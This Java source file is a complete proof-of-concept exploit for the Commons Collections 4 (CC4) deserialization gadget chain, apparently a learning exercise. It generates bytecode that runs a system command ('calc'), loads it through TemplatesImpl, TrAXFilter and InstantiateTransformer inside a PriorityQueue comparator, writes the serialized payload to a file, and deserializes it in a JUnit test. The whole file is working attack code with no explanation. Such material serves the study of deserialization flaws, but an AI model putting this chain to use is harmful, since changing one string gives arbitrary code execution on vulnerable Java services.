package org.example;

import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TrAXFilter;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import javassist.ClassPool;
import javassist.CtClass;
import javassist.CtConstructor;
import org.apache.commons.collections4.Transformer;
import org.apache.commons.collections4.comparators.TransformingComparator;
import org.apache.commons.collections4.functors.ChainedTransformer;
import org.apache.commons.collections4.functors.ConstantTransformer;
import org.apache.commons.collections4.functors.InstantiateTransformer;
import org.junit.Test;

import javax.xml.transform.Templates;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.util.PriorityQueue;

public class CC4 {
    public static void main(String[] args) throws Exception {
        ClassPool pool = ClassPool.getDefault();
        CtClass superclass = pool.get("com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet");
        CtClass ctClass = pool.makeClass("Test");
        ctClass.setSuperclass(superclass);
        CtConstructor ctConstructor = ctClass.makeClassInitializer();
        ctConstructor.setBody("Runtime.getRuntime().exec(\"calc\");");
        byte[] bytecode = ctClass.toBytecode();

        TemplatesImpl templates = new TemplatesImpl();
        Class<? extends TemplatesImpl> templatesClass = templates.getClass();
        Field name = templatesClass.getDeclaredField("_name");
        name.setAccessible(true);
        name.set(templates,"abc");
        Field bytecodes = templatesClass.getDeclaredField("_bytecodes");
        bytecodes.setAccessible(true);
        bytecodes.set(templates,new byte[][]{bytecode});
        Field tfactory = templatesClass.getDeclaredField("_tfactory");
        tfactory.setAccessible(true);
        tfactory.set(templates,new TransformerFactoryImpl());

        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(TrAXFilter.class),
                new InstantiateTransformer(new Class[]{Templates.class},new Object[]{templates})
        };
        ChainedTransformer chainedTransformer = new ChainedTransformer(transformers);

        TransformingComparator transformingComparator = new TransformingComparator(chainedTransformer);

        PriorityQueue priorityQueue = new PriorityQueue(transformingComparator);
        Class<? extends PriorityQueue> queueClass = priorityQueue.getClass();
        Field sizes = queueClass.getDeclaredField("size");
        sizes.setAccessible(true);
        sizes.set(priorityQueue,2);

        Field queue = queueClass.getDeclaredField("queue");
        queue.setAccessible(true);
        queue.set(priorityQueue,new Object[]{1,2});

        serialization(priorityQueue);
    }

    public static void serialization(Object obj) throws Exception{
        ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("ser.txt"));
        oos.writeObject(obj);
        oos.close();
    }

    @Test
    public void deserialization() throws Exception{
        ObjectInputStream ois = new ObjectInputStream(new FileInputStream("ser.txt"));
        ois.readObject();
    }
}